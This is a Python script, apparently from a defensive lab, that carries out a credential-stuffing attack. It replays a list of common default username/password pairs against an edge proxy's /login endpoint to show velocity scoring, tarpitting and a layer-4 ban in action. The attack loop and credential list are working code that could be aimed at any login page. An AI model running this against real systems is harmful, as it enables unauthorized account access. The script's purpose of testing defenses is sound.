"""Credential stuffing against /login — the classic breach-list replay.

The edge tracks POST velocity to auth endpoints per IP. A successful
login resets the counter; failures accumulate. Cross the threshold and
the scoring engine escalates: tarpit, then a layer-4 nftables ban.
"""
import os
import time
import urllib.error
import urllib.request
import urllib.parse

EDGE = os.environ.get("EDGE", "http://edge:8091")
TIMEOUT = float(os.environ.get("ATTACK_TIMEOUT") or "20")

CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "123456"),
    ("admin", "admin123"), ("root", "root"), ("admin", "letmein"),
    ("admin", "qwerty"), ("test", "test"), ("admin", "passw0rd"),
    ("administrator", "password"), ("admin", "1q2w3e4r"), ("user", "user"),
    ("admin", "iloveyou"), ("demo", "wrong-pass"), ("admin", "hunter2"),
]

UA = "python-requests/2.31.0"


def attempt(user: str, pw: str):
    data = urllib.parse.urlencode({"username": user, "password": pw}).encode()
    req = urllib.request.Request(
        EDGE + "/login", data=data, method="POST",
        headers={"User-Agent": UA, "Content-Type": "application/x-www-form-urlencoded"})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return r.status, time.time() - t0, r.read()
    except urllib.error.HTTPError as e:
        # the tarpit drip-feeds the error body — reading it can outlast
        # the timeout. The status already carries the signal; a body that
        # never finishes IS the tarpit note, so don't die trying.
        try:
            body = e.read()
        except Exception:
            body = b""
        return e.code, time.time() - t0, body
    except Exception as e:
        return -1, time.time() - t0, str(e).encode()


def main() -> None:
    print(f"\n\033[1m[*] credential stuffing {EDGE}/login — {len(CREDS)} pairs\033[0m\n")
    for i, (u, p) in enumerate(CREDS, 1):
        status, dt, body = attempt(u, p)
        note = ""
        if b"nginx" in body:
            note = "  ← nginx 404 (scored out — the login page 'stopped existing')"
        elif dt > 4:
            note = f"  ← {dt:.0f}s of nothing — tarpit holding you, or the L4 ban blackholing you entirely"
        print(f"[{i:02}] {u}:{p:22} status={status} {dt*1000:6.0f}ms{note}")
        time.sleep(0.3)
    print("\n[*] check the events feed:  docker compose run --rm attacks watch")
    print("[*] look for credstuff events, score escalation, and your ban.\n")


if __name__ == "__main__":
    main()
